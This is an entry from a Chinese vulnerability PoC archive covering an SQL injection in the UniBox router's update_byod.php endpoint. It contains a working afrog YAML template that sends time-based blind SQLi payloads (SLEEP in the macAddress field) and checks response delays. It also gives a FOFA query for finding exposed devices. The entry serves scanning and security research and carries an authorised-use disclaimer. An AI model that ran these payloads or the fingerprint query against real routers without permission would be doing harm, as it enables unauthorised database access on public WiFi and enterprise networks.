---
title: 'unibox-router-update-byod-sqli: Unibox路由器update_byod.php-SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Unibox路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/unibox-router-update-byod-sqli.yaml
biupoc_url: https://poc.biu.life/ti/wkw_JVDTrKu8EO_wTEicz8P_T-sSjtJwXIqNn6r7w_Pm_cMZhgtmd9U1hfl2MY93d2EblpKBlSZrd4rmdB0glAaTPbBDQi18OcCsynXdEbTHNO0W34smdQ3TTpWCtuM
references:
- https://www.ddpoc.com/DVB-2025-9513.html
- https://github.com/kk12-30/2025hvv
- https://www.exploit-db.com/exploits/51610
- https://medium.com/system-weakness/cve-2023-34635-unibox-3-0-3-1-sql-injection-login-bypass-fc33004e70c0
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ddpoc.com/DVB-2024-6265.html
---

# unibox-router-update-byod-sqli: Unibox路由器update_byod.php-SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wkw_JVDTrKu8EO_wTEicz8P_T-sSjtJwXIqNn6r7w_Pm_cMZhgtmd9U1hfl2MY93d2EblpKBlSZrd4rmdB0glAaTPbBDQi18OcCsynXdEbTHNO0W34smdQ3TTpWCtuM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Unibox路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UniBox 路由器是一款集成网络控制功能的设备，广泛用于公共 WiFi 热点和企业网络管理。然而，其 update_byod.php 接口存在 SQL 注入漏洞，攻击者可利用该漏洞获取数据库权限，进而访问敏感信息。fofa：body="Unibox" && body="Controller" || body="www.wifi-soft.com"

## PoC

```yaml
id: unibox-router-update-byod-sqli

info:
  name: Unibox路由器update_byod.php-SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    UniBox 路由器是一款集成网络控制功能的设备，广泛用于公共 WiFi 热点和企业网络管理。然而，其 update_byod.php 接口存在 SQL 注入漏洞，攻击者可利用该漏洞获取数据库权限，进而访问敏感信息。
    fofa：body="Unibox" && body="Controller" || body="www.wifi-soft.com"
  reference:
    - https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/unibox%E8%B7%AF%E7%94%B1%E5%99%A8/unibox%E8%B7%AF%E7%94%B1%E5%99%A8postprosa%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
  tags: unibox,router,sqli
  created: 2025/08/26

rules:
  r0:
    request:
      method: POST
      path: /authentication/update_byod.php
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        update=1&macAddress=1'AND (SELECT 2222 FROM (SELECT(SLEEP(5)))ogZo) AND 'NXsn'='NXsn&oldMacAddress=
    expression: |
      response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000

  r1:
    request:
      method: POST
      path: /authentication/update_byod.php
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        update=1&macAddress=1'AND (SELECT 2222 FROM (SELECT(SLEEP(10)))ogZo) AND 'NXsn'='NXsn&oldMacAddress=
    expression: |
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_unibox-router-update-byod-sqli-unibox路由器update-byod-php-sql注入漏洞.yaml`](../../pocs/2025/2025_unibox-router-update-byod-sqli-unibox路由器update-byod-php-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/unibox-router-update-byod-sqli.yaml
- https://www.ddpoc.com/DVB-2025-9513.html
- https://github.com/kk12-30/2025hvv
- https://www.exploit-db.com/exploits/51610
- https://medium.com/system-weakness/cve-2023-34635-unibox-3-0-3-1-sql-injection-login-bypass-fc33004e70c0
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ddpoc.com/DVB-2024-6265.html
